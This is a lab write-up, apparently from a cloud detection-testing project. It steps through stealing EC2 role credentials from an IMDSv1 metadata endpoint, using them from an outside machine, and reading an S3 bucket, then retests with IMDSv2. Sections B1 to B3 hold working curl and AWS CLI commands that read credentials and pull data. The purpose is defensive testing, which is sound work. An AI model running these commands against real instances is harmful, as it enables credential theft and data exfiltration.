# Scenario B: stolen EC2 instance credentials

The story: an attacker who has a foothold on a web server reads the server's
temporary AWS keys from the instance metadata service, then uses those keys
from a machine outside AWS to read a data bucket.

All of this runs only against my own lab account, from my own Mac.

The server uses IMDSv1 on purpose (HttpTokens = optional). IMDSv1 hands out the
keys to any process on the instance with no proof of identity. IMDSv2 (the fixed
mode) first makes you fetch a short-lived token with a PUT request, so a simple
read like the one below returns nothing.

| Step | What the attacker does | MITRE ATT&CK |
| --- | --- | --- |
| B1 | Read the role name and its temporary keys from http://169.254.169.254 on the instance | T1552.005 Unsecured Credentials: Cloud Instance Metadata API |
| B2 | Use those keys from my Mac | T1078.004 Valid Accounts: Cloud Accounts |
| B3 | Read the data bucket with the stolen keys | T1530 Data from Cloud Storage |

Expected GuardDuty finding: UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS
(default severity High). Whether and how fast it fires here is measured, not assumed.

## B1: read the keys from inside the server

Open a Session Manager shell on the instance (no SSH, no open ports):

    aws ssm start-session --target INSTANCE-ID --profile lab-admin

Inside the shell, get the role name, then its keys (IMDSv1 needs no token):

    curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
    curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME

The second command prints AccessKeyId, SecretAccessKey and Token.

## B2: use the keys from my Mac

In a new Terminal window on the Mac, set the three values as environment
variables (these are temporary keys, not my lab-admin profile):

    export AWS_ACCESS_KEY_ID=STOLEN-KEY-ID
    export AWS_SECRET_ACCESS_KEY=STOLEN-SECRET
    export AWS_SESSION_TOKEN=STOLEN-TOKEN

Confirm who the keys belong to:

    aws sts get-caller-identity

## B3: read the data bucket

    aws s3 ls s3://BUCKET-NAME --recursive
    aws s3 cp s3://BUCKET-NAME/exports/fake_customers.csv -

## Fixed-mode retest

With lab_mode = fixed (IMDSv2 required), the B1 read returns nothing without a
token, so the attacker never gets the keys. Recorded in docs/results.md.